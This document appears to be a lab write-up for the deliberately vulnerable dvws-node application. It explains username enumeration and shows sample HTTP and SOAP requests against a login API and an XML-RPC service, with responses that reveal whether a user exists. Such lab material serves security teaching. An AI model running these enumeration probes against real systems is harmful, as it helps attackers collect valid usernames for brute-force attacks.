### Introduction

Username enumeration is an reconnaissance attack activity in which an attacker tries to retrieve valid usernames from a API/application which can be used to conduct a brute force attack. Areas within an application most vulnerable to this type of attack are login pages, registration pages or password reset pages.


### Details

Multiple areas within dvws-node allows enumeration of usernames.

1. Login API

```
POST /api/v2/users HTTP/1.1
Host: dvws.local
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:88.0) Gecko/20100101 Firefox/88.0
Accept: application/json, text/plain, */*
Accept-Language: en-GB,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 30
Origin: http://target.local
Connection: close
Referer: http://target.local/

username=test&password=testsss
```

```
HTTP/1.1 409 Conflict
X-Powered-By: Express
Access-Control-Allow-Origin: http://target.local
Vary: Origin
Access-Control-Allow-Credentials: true
Cache-Control: no-store, no-cache, must-revalidate, private
Content-Type: text/plain
Date: Sat, 07 Aug 2021 22:36:00 GMT
Connection: close
Content-Length: 24

User test already exists
```

2. XML-RPC Service

```
POST /dvwsuserservice/ HTTP/1.1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4164.0 Safari/537.36 autochrome/red
Connection: close
SOAPAction: Username
Content-Type: text/xml;charset=UTF-8
Host: dvws.local
Content-Length: 469

<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:urn="urn:examples:usernameservice">
   <soapenv:Header/>
   <soapenv:Body>
      <urn:Username soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
         <username xsi:type="xsd:string">foobar</username>
      </urn:Username>
   </soapenv:Body>
</soapenv:Envelope>
```
```
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: application/xml; charset=utf-8
Content-Length: 533
ETag: W/"215-4nRSSCqxxAg/myMHLU8p7f/9Ezo"
Date: Fri, 05 Jun 2020 23:54:38 GMT
Connection: close

<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:urn="urn:examples:helloservice">
  <soapenv:Header/>
  <soapenv:Body>
    <urn:UsernameResponse soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
      <username xsi:type="xsd:string">User Exists:foobar</username>
    </urn:UsernameResponse>
  </soapenv:Body>
</soapenv:Envelope>
```
